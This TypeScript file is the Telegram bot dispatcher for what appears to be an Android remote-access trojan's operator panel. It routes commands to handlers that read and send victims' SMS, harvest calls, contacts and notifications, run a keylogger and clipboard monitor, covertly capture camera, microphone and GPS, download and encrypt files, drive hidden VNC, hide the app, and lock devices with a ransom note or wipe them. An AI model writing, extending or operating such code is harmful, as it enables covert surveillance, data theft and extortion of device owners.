import { sendMessage } from './telegram-api.js';
import type { BotContext, Screen } from './bot-context.js';
import { verifySession, loginWithCredentials, type SessionStatus } from './bot-session.js';
import { getChatState, resetForScreen, setMode, deleteChatState, pruneStates, getList, type InputMode } from './bot-state.js';
import { getState } from '../devices/client-repository.js';
import { welcomeText, helpText, mainMenuScreen, accountScreen, logoutHandler, togglePush, render } from './handlers-core.js';
import { esc } from './bot-views.js';
import {
  devicesScreen,
  deviceScreen,
  deviceInfoScreen,
  exportDevice,
  deleteDeviceConfirmScreen,
  deleteDeviceHandler,
} from './handlers-devices.js';
import {
  smsScreen,
  smsThreadScreen,
  smsRefresh,
  smsReplyPrompt,
  smsSendSubmit,
  smsDeleteThread,
  smsDeleteThreadConfirm,
  smsMarkRead,
  callsScreen,
  callDetailScreen,
  callsRefresh,
  callDialStart,
  callDialGo,
  callDelete,
  callClearConfirm,
  callClearGo,
  contactsScreen,
  contactDetailScreen,
  contactsRefresh,
  contactAddStart,
  contactAddSubmit,
  contactEditStart,
  contactDelete,
  contactClearConfirm,
  contactClearGo,
  notificationsScreen,
  notificationDetailScreen,
  notificationsRefresh,
  notificationsClearAll,
  notificationClearOne,
  notificationReplyPrompt,
  notificationReplySubmit,
  notificationSendStart,
  notificationSendSubmit,
  notificationRequestAccess,
  notificationStatusDetailed,
  clipboardScreen,
  clipboardRead,
  clipboardSetPrompt,
  clipboardSetSubmit,
  clipboardMonitor,
  clipboardMonitorStatus,
  clipboardClear,
  clipboardDetailScreen,
  clipboardDelete,
  keyloggerScreen,
  keyloggerStatus,
} from './handlers-data.js';
import {
  cameraScreen,
  cameraCapture,
  cameraCaptureFromList,
  cameraListScreen,
  cameraStatus,
  cameraZoom,
  cameraRecord,
  cameraFlashToggle,
  cameraQualityToggle,
  cameraAudioToggle,
  cameraTorch,
  micScreen,
  micSecondsSet,
  micRecord,
  micStop,
  micStatus,
  filesListScreen,
  fileDetailScreen,
  fileDownload,
  fileRead,
  fileInfo,
  fileRenamePrompt,
  fileRenameSubmit,
  fileDelete,
  fileMkdirPrompt,
  fileMkdirSubmit,
  fileSearchPrompt,
  fileSearchSubmit,
  fileCryptPrompt,
  fileCryptSubmit,
  gpsScreen,
  gpsGet,
  gpsStream,
  gpsStatus,
  gpsIntervalPrompt,
  gpsIntervalSubmit,
  downloadsScreen,
  downloadsTypeScreen,
  downloadsSend,
  downloadDeleteConfirm,
  downloadDeleteGo,
  makeSender,
} from './handlers-media.js';
import {
  appsScreen,
  appsRefresh,
  appDetailScreen,
  appByIndex,
  appOpen,
  appDetails,
  appForceStop,
  appClearCache,
  appClearData,
  appPermissions,
  appUninstallConfirm,
  appUninstallGo,
  wifiScreen,
  wifiScan,
  wifiConnectPrompt,
  wifiConnectSubmit,
  wifiDisconnect,
  wifiSetEnabled,
  wifiNetworkDetail,
  permissionsScreen,
  permissionsReport,
  permissionCheckPrompt,
  permissionCheckSubmit,
  permissionRequest,
  hvncScreen,
  hvncStop,
  hvncStatus,
  unlockScreen,
  unlockStart,
  unlockLock,
  unlockCancel,
  unlockStatus,
  ransomeScreen,
  ransomeLockPrompt,
  ransomeLockSubmit,
  ransomeUnlockPrompt,
  ransomeUnlockSubmit,
  ransomeNotePrompt,
  ransomeNoteSubmit,
  ransomeRefresh,
  ransomeForceClear,
  ransomeWipeConfirm,
  ransomeWipeGo,
  fasonScreen,
  fasonHide,
  fasonStatus,
} from './handlers-system.js';
import { HttpError } from '../../shared/errors/index.js';
import { log, errMsg } from '../../shared/logger/index.js';

async function safeHandle(chatId: string, label: string, fn: () => Promise<Screen | null | void>): Promise<Screen | null> {
  try {
    const result = await fn();
    return (result as Screen) ?? null;
  } catch (err) {
    const message = err instanceof HttpError ? err.message : 'Something went wrong. Please try again.';
    log.warn(`telegram handler ${label} failed for ${chatId}: ${errMsg(err)}`);
    return { text: `⚠️ ${message}` };
  }
}

interface UpdatePayload {
  chatId: string;
  messageId?: number;
  text?: string;
  callbackData?: string;
  callbackId?: string;
  telegramUsername: string | null;
}

function sessionContextMessage(reason: Exclude<SessionStatus, { ok: true }>['reason']): string {
  switch (reason) {
    case 'expired':
      return '⏳ Session expired. Send /start to log in again.';
    case 'banned':
      return '🚫 This account is banned.';
    case 'gone':
      return '🚫 This account no longer exists.';
    case 'no_access':
      return '🚫 Telegram access is not enabled for your account.';
    default:
      return '🔒 Not logged in. Send /start to begin.';
  }
}

async function startLoginFlow(token: string, chatId: string, reason: Exclude<SessionStatus, { ok: true }>['reason']): Promise<void> {
  if (reason === 'banned' || reason === 'gone' || reason === 'no_access') {
    await sendMessage(token, chatId, sessionContextMessage(reason));
    return;
  }
  resetForScreen(chatId);
  setMode(chatId, 'login_identifier');
  await sendMessage(token, chatId, welcomeText());
  await sendMessage(token, chatId, '🔑 <b>Step 1 of 2</b>\n\nSend your username or email.');
}

async function handleLoginInput(token: string, chatId: string, mode: InputMode, text: string, telegramUsername: string | null): Promise<void> {
  const state = getChatState(chatId);
  if (mode === 'login_identifier') {
    const identifier = text.trim();
    if (!identifier || identifier.length > 254 || identifier.startsWith('/')) {
      await sendMessage(token, chatId, '⚠️ Send a valid username or email, or use /menu to cancel.');
      return;
    }
    setMode(chatId, 'login_password', { loginIdentifier: identifier });
    await sendMessage(token, chatId, '🔑 <b>Step 2 of 2</b>\n\nSend your password.\n\n<i>Tip: delete this message after sending.</i>');
    return;
  }

  const identifier = String(state.data.loginIdentifier ?? '');
  if (!identifier) {
    setMode(chatId, 'login_identifier');
    await sendMessage(token, chatId, '🔑 Send your username or email first, or use /menu to cancel.');
    return;
  }
  try {
    await loginWithCredentials(identifier, text, chatId, telegramUsername);
    const fresh = verifySession(chatId);
    if (!fresh.ok) throw new HttpError(500, 'Login failed. Try again.');
    const freshCtx: BotContext = {
      token,
      chatId,
      state: resetForScreen(chatId),
      session: fresh.session,
      telegramUsername,
    };
    await sendMessage(token, chatId, `✅ Logged in as <b>${esc(freshCtx.session.sessionUser.username)}</b>`);
    await render(freshCtx, mainMenuScreen(freshCtx.session.sessionUser.username), true);
  } catch (err) {
    const message = err instanceof HttpError ? err.message : 'Login failed. Try again.';
    resetForScreen(chatId);
    setMode(chatId, 'login_identifier');
    await sendMessage(token, chatId, `⚠️ ${esc(message)}\n\nSend your username or email to try again, or use /menu to cancel.`);
  }
}

export async function handleUpdate(token: string, payload: UpdatePayload): Promise<void> {
  const { chatId } = payload;
  pruneStates();

  if (payload.callbackData) {
    await handleCallback(token, chatId, payload.callbackData, payload.telegramUsername);
    return;
  }

  const text = (payload.text ?? '').trim();
  if (text.startsWith('/')) {
    await handleCommand(token, chatId, text.toLowerCase().split(/\s+/)[0], payload.telegramUsername);
    return;
  }

  const state = getChatState(chatId);
  if (state.mode === 'login_identifier' || state.mode === 'login_password') {
    await handleLoginInput(token, chatId, state.mode, text, payload.telegramUsername);
    return;
  }
  if (state.mode) {
    await handleTextInput(token, chatId, state.mode, text, payload.telegramUsername);
    return;
  }

  const status = verifySession(chatId);
  if (!status.ok) {
    await startLoginFlow(token, chatId, status.reason);
    return;
  }
  await sendMessage(token, chatId, '🤖 Unknown input. Use /menu.');
}

async function handleCommand(token: string, chatId: string, command: string, telegramUsername: string | null): Promise<void> {
  const status = verifySession(chatId);
  if (command === '/start' || command === '/menu') {
    if (!status.ok) {
      await startLoginFlow(token, chatId, status.reason);
      return;
    }
    deleteChatState(chatId);
    const state = resetForScreen(chatId);
    const ctx: BotContext = { token, chatId, state, session: status.session, telegramUsername };
    await render(ctx, mainMenuScreen(status.session.sessionUser.username), true);
    return;
  }
  if (command === '/help') {
    await sendMessage(token, chatId, helpText());
    return;
  }
  if (command === '/logout') {
    if (status.ok) {
      const ctx: BotContext = { token, chatId, state: getChatState(chatId), session: status.session, telegramUsername };
      await logoutHandler(ctx);
      deleteChatState(chatId);
    } else {
      await sendMessage(token, chatId, sessionContextMessage(status.ok ? 'no_link' : status.reason));
    }
    return;
  }
  await sendMessage(token, chatId, '🤖 Unknown command. Use /menu.');
}

async function handleCallback(token: string, chatId: string, data: string, telegramUsername: string | null): Promise<void> {
  const parts = data.split(':');
  const [action] = parts;

  const status = verifySession(chatId);
  if (!status.ok) {
    await sendMessage(token, chatId, sessionContextMessage(status.reason));
    return;
  }

  const state = getChatState(chatId);
  state.mode = null;
  const ctx: BotContext = {
    token,
    chatId,
    state,
    session: status.session,
    telegramUsername,
  };
  const sender = makeSender(ctx, token, chatId);

  const screen = await safeHandle(chatId, action, async (): Promise<Screen | null> => {
    switch (action) {
      case 'menu': {
        deleteChatState(chatId);
        const fresh = getChatState(chatId);
        const freshCtx: BotContext = { token, chatId, state: fresh, session: status.session, telegramUsername };
        await render(freshCtx, mainMenuScreen(status.session.sessionUser.username));
        return null;
      }
      case 'account':
        return accountScreen(ctx);
      case 'help':
        return { text: helpText() };
      case 'push':
        return togglePush(ctx);
      case 'logout':
        await logoutHandler(ctx);
        deleteChatState(chatId);
        return null;
      case 'devs':
      case 'devs:': {
        const page = Number(parts[1] ?? 0) || 0;
        return devicesScreen(ctx, page);
      }
      case 'dev': {
        const deviceId = parts[1];
        const page = Number(parts[2] ?? 0) || 0;
        ctx.state.page = page;
        return deviceScreen(ctx, deviceId);
      }
      case 'export': {
        await exportDevice(ctx, parts[1], (buf, filename, caption) => sender.document({ filename, contentType: 'application/zip', data: buf }, caption));
        return null;
      }
      case 'del':
        return deleteDeviceConfirmScreen(ctx, parts[1]);
      case 'delyes':
        return deleteDeviceHandler(ctx, parts[1]);
      case 'tab': {
        const tab = parts[1];
        const deviceId = parts[2];
        const page = Number(parts[3] ?? 0) || 0;
        ctx.state.deviceId = deviceId;
        ctx.state.tab = tab;
        ctx.state.page = page;
        return tabScreen(ctx, tab, deviceId, page);
      }
      case 'inforef':
        return deviceInfoScreen(ctx, parts[1], true);
      case 'smsp':
        return smsScreen(ctx, parts[1], Number(parts[2] ?? 0));
      case 's':
        return smsThreadScreen(ctx, parts[1], index(parts, 2));
      case 'srep':
        return smsReplyPrompt(ctx, parts[1], index(parts, 2));
      case 'sdel':
        return smsDeleteThread(ctx, parts[1], index(parts, 2));
      case 'sdelyes':
        return smsDeleteThreadConfirm(ctx, parts[1], index(parts, 2));
      case 'sread':
        return smsMarkRead(ctx, parts[1], index(parts, 2));
      case 'smsref':
        return smsRefresh(ctx, parts[1]);
      case 'smssend': {
        setMode(chatId, 'sms_phone', { deviceId: parts[1], intent: 'sms' });
        return { text: '✍️ New SMS\n\nSend the phone number first.', keyboard: { inline_keyboard: [[{ text: '❌ Cancel', callback_data: `smsp:${parts[1]}:0` }]] } };
      }
      case 'callp':
        return callsScreen(ctx, parts[1], Number(parts[2] ?? 0));
      case 'c':
        return callDetailScreen(ctx, parts[1], index(parts, 2));
      case 'cdial': {
        const call = (ctx.state.lists.get(`calls:${parts[1]}`) ?? [])[index(parts, 2)] as Record<string, unknown> | undefined;
        return callDialStart(ctx, parts[1], call ? String(call.number ?? '') : undefined);
      }
      case 'cdel':
        return callDelete(ctx, parts[1], index(parts, 2));
      case 'callclear':
        return callClearConfirm(ctx, parts[1]);
      case 'callcleyes':
        return callClearGo(ctx, parts[1]);
      case 'callref':
        return callsRefresh(ctx, parts[1]);
      case 'calldial':
        return callDialStart(ctx, parts[1]);
      case 'cdialgo':
        return callDialGo(ctx, parts[1], decodeURIComponent(parts[2] ?? ''));
      case 'ctp':
        return contactsScreen(ctx, parts[1], Number(parts[2] ?? 0));
      case 'ct':
        return contactDetailScreen(ctx, parts[1], index(parts, 2));
      case 'ctdel':
        return contactDelete(ctx, parts[1], index(parts, 2));
      case 'ctedit':
        return contactEditStart(ctx, parts[1], index(parts, 2));
      case 'ctclear':
        return contactClearConfirm(ctx, parts[1]);
      case 'ctcleyes':
        return contactClearGo(ctx, parts[1]);
      case 'ctref':
        return contactsRefresh(ctx, parts[1]);
      case 'ctadd':
        return contactAddStart(ctx, parts[1]);
      case 'np':
        return notificationsScreen(ctx, parts[1], Number(parts[2] ?? 0));
      case 'n':
        return notificationDetailScreen(ctx, parts[1], index(parts, 2));
      case 'nrep':
        return notificationReplyPrompt(ctx, parts[1], index(parts, 2));
      case 'nclear1':
        return notificationClearOne(ctx, parts[1], index(parts, 2));
      case 'nref':
        return notificationsRefresh(ctx, parts[1]);
      case 'nclear':
        return notificationsClearAll(ctx, parts[1]);
      case 'nsend':
        return notificationSendStart(ctx, parts[1]);
      case 'nstat':
        return notificationStatusDetailed(ctx, parts[1]);
      case 'notifreq':
        return notificationRequestAccess(ctx, parts[1]);
      case 'clip':
        return clipboardScreen(ctx, parts[1], Number(parts[2] ?? 0));
      case 'cl':
        return clipboardDetailScreen(ctx, parts[1], index(parts, 2));
      case 'clread':
        return clipboardRead(ctx, parts[1]);
      case 'clset':
        return clipboardSetPrompt(ctx, parts[1]);
      case 'clmon':
        return clipboardMonitor(ctx, parts[1], parts[2] === '1');
      case 'clclear':
        return clipboardClear(ctx, parts[1]);
      case 'cldel':
        return clipboardDelete(ctx, parts[1], index(parts, 2));
      case 'clipstat':
        return clipboardMonitorStatus(ctx, parts[1]);
      case 'klp':
        return keyloggerScreen(ctx, parts[1], Number(parts[2] ?? 0));
      case 'klstat':
        return keyloggerStatus(ctx, parts[1]);
      case 'camcap':
        return cameraCapture(ctx, parts[1], parts[2] ?? 'back', sender);
      case 'camcapl':
        return cameraCaptureFromList(ctx, parts[1], index(parts, 2), sender);
      case 'camlist':
        return cameraListScreen(ctx, parts[1]);
      case 'camstat':
        return cameraStatus(ctx, parts[1]);
      case 'camzoom':
        return cameraZoom(ctx, parts[1], parts[2] ?? 'out');
      case 'camrec':
        return cameraRecord(ctx, parts[1], parts[2] ?? 'stop', sender);
      case 'camflash':
        return cameraFlashToggle(ctx, parts[1]);
      case 'camq':
        return cameraQualityToggle(ctx, parts[1]);
      case 'camaud':
        return cameraAudioToggle(ctx, parts[1]);
      case 'camtorch':
        return cameraTorch(ctx, parts[1], parts[2] === '1');
      case 'micrec':
        return micRecord(ctx, parts[1], sender);
      case 'micsec':
        return micSecondsSet(ctx, parts[1], parts[2] ?? '30');
      case 'micstop':
        return micStop(ctx, parts[1]);
      case 'micstat':
        return micStatus(ctx, parts[1]);
      case 'fl':
        return filesListScreen(ctx, parts[1], decodeURIComponent(parts[2] ?? '/'));
      case 'fe':
        return fileDetailScreen(ctx, parts[1], index(parts, 2));
      case 'fdl':
        return fileDownload(ctx, parts[1], index(parts, 2), sender);
      case 'frd':
        return fileRead(ctx, parts[1], index(parts, 2), sender);
      case 'finfo':
        return fileInfo(ctx, parts[1], index(parts, 2));
      case 'frn':
        return fileRenamePrompt(ctx, parts[1], index(parts, 2));
      case 'fdel':
        return fileDelete(ctx, parts[1], index(parts, 2));
      case 'fenc':
        return fileCryptPrompt(ctx, parts[1], index(parts, 2), 'encrypt');
      case 'fdec':
        return fileCryptPrompt(ctx, parts[1], index(parts, 2), 'decrypt');
      case 'fsearch':
        return fileSearchPrompt(ctx, parts[1]);
      case 'fmkdir':
        return fileMkdirPrompt(ctx, parts[1]);
      case 'gpsget':
        return gpsGet(ctx, parts[1], sender);
      case 'gpsstream':
        return gpsStream(ctx, parts[1], Number(parts[2] ?? 0));
      case 'gpsstat':
        return gpsStatus(ctx, parts[1]);
      case 'gpsint':
        return gpsIntervalPrompt(ctx, parts[1]);
      case 'dl':
        return downloadsTypeScreen(ctx, parts[2] ?? ctx.state.deviceId ?? '', parts[1], Number(parts[3] ?? 0));
      case 'dlp':
        return downloadsTypeScreen(ctx, parts[2], parts[1], Number(parts[3] ?? 0));
      case 'dlopen':
        return downloadsSend(ctx, parts[2], parts[1], index(parts, 3), sender);
      case 'dldel':
        return downloadDeleteConfirm(ctx, parts[2], parts[1], index(parts, 3));
      case 'dldelyes':
        return downloadDeleteGo(ctx, parts[2], parts[1], index(parts, 3));
      case 'app':
        return appsScreen(ctx, parts[1], Number(parts[2] ?? 0), parts[3] === '1');
      case 'appref':
        return appsRefresh(ctx, parts[1], parts[2] === '1');
      case 'ap':
        return appDetailScreen(ctx, parts[1], (ctx.state.data.appsSystem as boolean) ?? false, index(parts, 2));
      case 'apopen':
        return appOpen(ctx, parts[1], appByIndex(ctx, parts[1], index(parts, 2)) ?? {});
      case 'apdetails':
        return appDetails(ctx, parts[1], appByIndex(ctx, parts[1], index(parts, 2)) ?? {});
      case 'apstop':
        return appForceStop(ctx, parts[1], appByIndex(ctx, parts[1], index(parts, 2)) ?? {});
      case 'apcache':
        return appClearCache(ctx, parts[1], appByIndex(ctx, parts[1], index(parts, 2)) ?? {});
      case 'apdata':
        return appClearData(ctx, parts[1], appByIndex(ctx, parts[1], index(parts, 2)) ?? {});
      case 'apperm':
        return appPermissions(ctx, parts[1], appByIndex(ctx, parts[1], index(parts, 2)) ?? {});
      case 'apunin':
        return appUninstallConfirm(ctx, parts[1], index(parts, 2));
      case 'apuningo': {
        const app = appByIndex(ctx, parts[1], index(parts, 2));
        if (!app) return { text: '⚠️ App no longer available.' };
        return appUninstallGo(ctx, parts[1], app);
      }
      case 'wifi':
        return wifiScreen(ctx, parts[1]);
      case 'wf':
        return wifiNetworkDetail(ctx, parts[1], index(parts, 2));
      case 'wfscan':
        return wifiScan(ctx, parts[1]);
      case 'wfstate':
        return wifiScreen(ctx, parts[1]);
      case 'wftoggle':
        return wifiSetEnabled(ctx, parts[1], parts[2] === '1');
      case 'wfdisconn':
        return wifiDisconnect(ctx, parts[1]);
      case 'wfconn': {
        const networks = ctx.state.lists.get(`wifi:${parts[1]}`) ?? [];
        const network = networks[index(parts, 2)] as Record<string, unknown> | undefined;
        const ssid = String(network?.ssid ?? network?.SSID ?? '');
        return wifiConnectPrompt(ctx, parts[1], ssid);
      }
      case 'perm':
        return permissionsScreen(ctx, parts[1]);
      case 'perrep':
        return permissionsReport(ctx, parts[1]);
      case 'percheck':
        return permissionCheckPrompt(ctx, parts[1]);
      case 'perreq':
        return permissionRequest(ctx, parts[1], parts[2] ?? 'all');
      case 'hvncstop':
        return hvncStop(ctx, parts[1]);
      case 'hvncstat':
        return hvncStatus(ctx, parts[1]);
      case 'unlockstart':
        return unlockStart(ctx, parts[1]);
      case 'unlocklock':
        return unlockLock(ctx, parts[1]);
      case 'unlockcancel':
        return unlockCancel(ctx, parts[1]);
      case 'unlockstat':
        return unlockStatus(ctx, parts[1]);
      case 'rlock':
        return ransomeLockPrompt(ctx, parts[1]);
      case 'runlock':
        return ransomeUnlockPrompt(ctx, parts[1]);
      case 'rnote':
        return ransomeNotePrompt(ctx, parts[1]);
      case 'rrefresh':
        return ransomeRefresh(ctx, parts[1]);
      case 'rforceclear':
        return ransomeForceClear(ctx, parts[1]);
      case 'rwipe':
        return ransomeWipeConfirm(ctx, parts[1]);
      case 'fhide':
        return fasonHide(ctx, parts[1], true);
      case 'fshow':
        return fasonHide(ctx, parts[1], false);
      case 'fstat':
        return fasonStatus(ctx, parts[1]);
      default:
        return { text: '🤖 Unknown action. Use /menu to start over.' };
    }
  });

  if (screen) {
    await render(ctx, screen, action === 'dev' || action === 'tab');
  }
}

function index(parts: string[], pos: number): number {
  const n = Number(parts[pos] ?? 0);
  return Number.isFinite(n) ? n : 0;
}

async function tabScreen(ctx: BotContext, tab: string, deviceId: string, page: number): Promise<Screen> {
  switch (tab) {
    case 'info':
      return deviceInfoScreen(ctx, deviceId);
    case 'apps': {
      const loaded = getList(ctx.state, `apps:${deviceId}:0`);
      if (loaded.length === 0 && page === 0) return appsRefresh(ctx, deviceId, false);
      ctx.state.data.appsSystem = false;
      return appsScreen(ctx, deviceId, page, false);
    }
    case 'permissions': {
      const stored = getState<unknown[]>(deviceId, 'permissions');
      if (!stored || stored.length === 0) return permissionsReport(ctx, deviceId);
      return permissionsScreen(ctx, deviceId);
    }
    case 'sms':
      return smsScreen(ctx, deviceId, page);
    case 'calls':
      return callsScreen(ctx, deviceId, page);
    case 'contacts':
      return contactsScreen(ctx, deviceId, page);
    case 'camera':
      return cameraScreen(ctx, deviceId);
    case 'mic':
      return micScreen(ctx, deviceId);
    case 'files':
      return filesListScreen(ctx, deviceId, String(ctx.state.data.filePath ?? '/'));
    case 'gps':
      return gpsScreen(ctx, deviceId);
    case 'clipboard':
      return clipboardScreen(ctx, deviceId, page);
    case 'notifications':
      return notificationsScreen(ctx, deviceId, page);
    case 'wifi':
      return wifiScreen(ctx, deviceId);
    case 'keylogger':
      return keyloggerScreen(ctx, deviceId, page);
    case 'hvnc':
      return hvncScreen(ctx, deviceId);
    case 'unlock':
      return unlockScreen(ctx, deviceId);
    case 'ransome':
      return ransomeScreen(ctx, deviceId);
    case 'fason':
      return fasonScreen(ctx, deviceId);
    case 'downloads':
      return downloadsScreen(ctx, deviceId);
    default:
      return { text: '🤖 Unknown section.' };
  }
}

async function handleTextInput(token: string, chatId: string, mode: InputMode, text: string, usernameForLink: string | null): Promise<void> {
  const state = getChatState(chatId);
  const status = verifySession(chatId);
  if (!status.ok) {
    deleteChatState(chatId);
    await sendMessage(token, chatId, sessionContextMessage(status.reason));
    return;
  }
  const ctx: BotContext = { token, chatId, state, session: status.session, telegramUsername: usernameForLink };
  const data = state.data;
  const deviceId = String(data.deviceId ?? state.deviceId ?? '');

  const respond = async (screen: Screen | null): Promise<void> => {
    state.mode = null;
    if (screen) await render(ctx, screen, true);
  };

  try {
    switch (mode) {
      case 'sms_phone': {
        if (data.intent === 'dial') {
          await respond(await callDialGo(ctx, deviceId, text));
          return;
        }
        const replyAddress = String(data.address ?? '');
        if (replyAddress) {
          await respond(await smsSendSubmit(ctx, deviceId, replyAddress, text));
          return;
        }
        data.smsAddress = text;
        state.mode = 'sms_text';
        await render(
          ctx,
          { text: `✍️ Message for <b>${escapeHtml(text)}</b>\n\nNow send the text.` },
          true,
        );
        return;
      }
      case 'sms_text':
        await respond(await smsSendSubmit(ctx, deviceId, String(data.smsAddress ?? ''), text));
        return;
      case 'clipboard_set':
        await respond(await clipboardSetSubmit(ctx, deviceId, text));
        return;
      case 'file_mkdir':
        await respond(await fileMkdirSubmit(ctx, deviceId, text));
        return;
      case 'file_rename': {
        const filePath = String(data.filePath ?? '');
        const newPath = filePath.replace(/[^/]*$/, '') + text;
        await respond(await fileRenameSubmit(ctx, deviceId, filePath, newPath));
        return;
      }
      case 'file_search':
        await respond(await fileSearchSubmit(ctx, deviceId, text));
        return;
      case 'file_encrypt':
        await respond(await fileCryptSubmit(ctx, deviceId, String(data.filePath ?? ''), 'encrypt', text));
        return;
      case 'file_decrypt':
        await respond(await fileCryptSubmit(ctx, deviceId, String(data.filePath ?? ''), 'decrypt', text));
        return;
      case 'wifi_pass':
        await respond(await wifiConnectSubmit(ctx, deviceId, String(data.ssid ?? ''), text));
        return;
      case 'notif_send_title':
        data.notifTitle = text;
        state.mode = 'notif_send_text';
        await render(ctx, { text: '📨 Now send the message.' }, true);
        return;
      case 'notif_send_text':
        await respond(await notificationSendSubmit(ctx, deviceId, String(data.notifTitle ?? ''), text));
        return;
      case 'notif_reply':
        await respond(await notificationReplySubmit(ctx, deviceId, text));
        return;
      case 'ransome_lock_pass':
        await respond(await ransomeLockSubmit(ctx, deviceId, text));
        return;
      case 'ransome_unlock_pass':
        await respond(await ransomeUnlockSubmit(ctx, deviceId, text));
        return;
      case 'ransome_note':
        await respond(await ransomeNoteSubmit(ctx, deviceId, text));
        return;
      case 'ransome_wipe_confirm':
        if (text.toUpperCase() === 'WIPE') {
          await respond(await ransomeWipeGo(ctx, deviceId));
        } else {
          state.mode = null;
          await sendMessage(token, chatId, '❌ Wipe cancelled.');
        }
        return;
      case 'contacts_add_name':
        data.addName = text;
        state.mode = 'contacts_add_number';
        await render(ctx, { text: '➕ Now send the phone number.' }, true);
        return;
      case 'contacts_add_number':
        data.addNumber = text;
        state.mode = 'contacts_add_email';
        await render(ctx, { text: '➕ Now send the email, or send - to skip.' }, true);
        return;
      case 'contacts_add_email': {
        const email = text === '-' ? '' : text;
        await respond(await contactAddSubmit(ctx, deviceId, String(data.addName ?? ''), String(data.addNumber ?? ''), email));
        return;
      }
      case 'perm_check':
        await respond(await permissionCheckSubmit(ctx, deviceId, text));
        return;
      case 'gps_interval': {
        const seconds = Number(text);
        if (!Number.isFinite(seconds) || seconds < 0) {
          await sendMessage(token, chatId, '⚠️ Send a number of seconds, 0 turns streaming off.');
          return;
        }
        await respond(gpsIntervalSubmit(ctx, deviceId, seconds));
        return;
      }
      case 'mic_seconds': {
        const seconds = Number(text);
        if (!Number.isFinite(seconds) || seconds < 5 || seconds > 300) {
          await sendMessage(token, chatId, '⚠️ Send a number between 5 and 300.');
          return;
        }
        data.micSeconds = seconds;
        state.mode = null;
        const { micScreen: ms } = await import('./handlers-media.js');
        await render(ctx, ms(ctx, deviceId), true);
        return;
      }
      default:
        state.mode = null;
        await sendMessage(token, chatId, '🤖 Input cancelled. Use /menu.');
        return;
    }
  } catch (err) {
    const message = err instanceof HttpError ? err.message : 'Something went wrong. Please try again.';
    log.warn(`telegram input ${mode} failed for ${chatId}: ${errMsg(err)}`);
    state.mode = null;
    await sendMessage(token, chatId, `⚠️ ${message}`);
  }
}

function escapeHtml(value: string): string {
  return value.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
}

export { sendMessage };
